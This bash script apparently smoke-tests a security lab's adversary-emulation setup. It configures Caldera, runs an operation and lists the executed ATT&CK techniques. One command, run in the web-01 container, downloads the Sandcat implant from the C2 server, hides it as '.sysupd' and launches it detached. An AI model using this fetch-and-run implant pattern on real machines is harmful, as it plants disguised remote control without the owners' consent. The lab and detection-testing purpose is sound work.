#!/usr/bin/env bash
# Smoke test of the attack path: place the first Caldera agent on web-01
# (assumed breach, R2.2), run one scenario, print the executed steps.
#   lab/scripts/smoke_caldera.sh [adversary_id]
set -euo pipefail
cd "$(dirname "$0")/.."
set -a; . secrets/lab.env; set +a
API=http://127.0.0.1:8888/api/v2
H=(-s -H "KEY: ${CALDERA_API_KEY_RED}" -H "Content-Type: application/json")
ADV="${1:-0c5a1e01-50c0-4c01-9000-000000000001}"   # S1 by default
SOURCE=5f1c2e7a-4b1d-4c8e-9f00-50c0c0110001
ATOMIC=aaa7c857-37a0-4c4a-85f7-4e9f7f30e31a

echo "==> faster beacons for the test"
curl "${H[@]}" -X PATCH "$API/config/agents" -d '{"sleep_min": 3, "sleep_max": 6, "untrusted_timer": 60, "watchdog": 0}' >/dev/null

echo "==> assumed breach: start the first agent on web-01"
docker exec soc-lab-web-01-1 bash -c 'cd /tmp && curl -s -X POST -H "file:sandcat.go" -H "platform:linux" http://caldera:8888/file/download -o .sysupd && chmod +x .sysupd && (setsid nohup ./.sysupd -server http://caldera:8888 -group red >/dev/null 2>&1 &)'
for _ in $(seq 1 30); do
  n=$(curl "${H[@]}" "$API/agents" | jq '[.[] | select(.host=="web-01")] | length')
  [ "$n" -ge 1 ] && break; sleep 2
done
curl "${H[@]}" "$API/agents" | jq -r '.[] | "agent \(.paw) host=\(.host) user=\(.username) pid=\(.pid)"'

echo "==> operation"
OP=$(curl "${H[@]}" -X POST "$API/operations" -d "{\"name\": \"smoke-$(date +%H%M%S)\", \"adversary\": {\"adversary_id\": \"$ADV\"}, \"source\": {\"id\": \"$SOURCE\"}, \"planner\": {\"id\": \"$ATOMIC\"}, \"group\": \"red\", \"auto_close\": true, \"jitter\": \"2/4\", \"state\": \"running\"}" | jq -r .id)
echo "operation $OP"
for _ in $(seq 1 120); do
  st=$(curl "${H[@]}" "$API/operations/$OP" | jq -r .state)
  [ "$st" = "finished" ] && break; sleep 5
done
echo "state: $st"
curl "${H[@]}" "$API/operations/$OP/links" | jq -r 'sort_by(.decide) | .[] | "\(.finish // "-")  \(.host)  \(.ability.technique_id)  \(.ability.name)  status=\(.status)"'
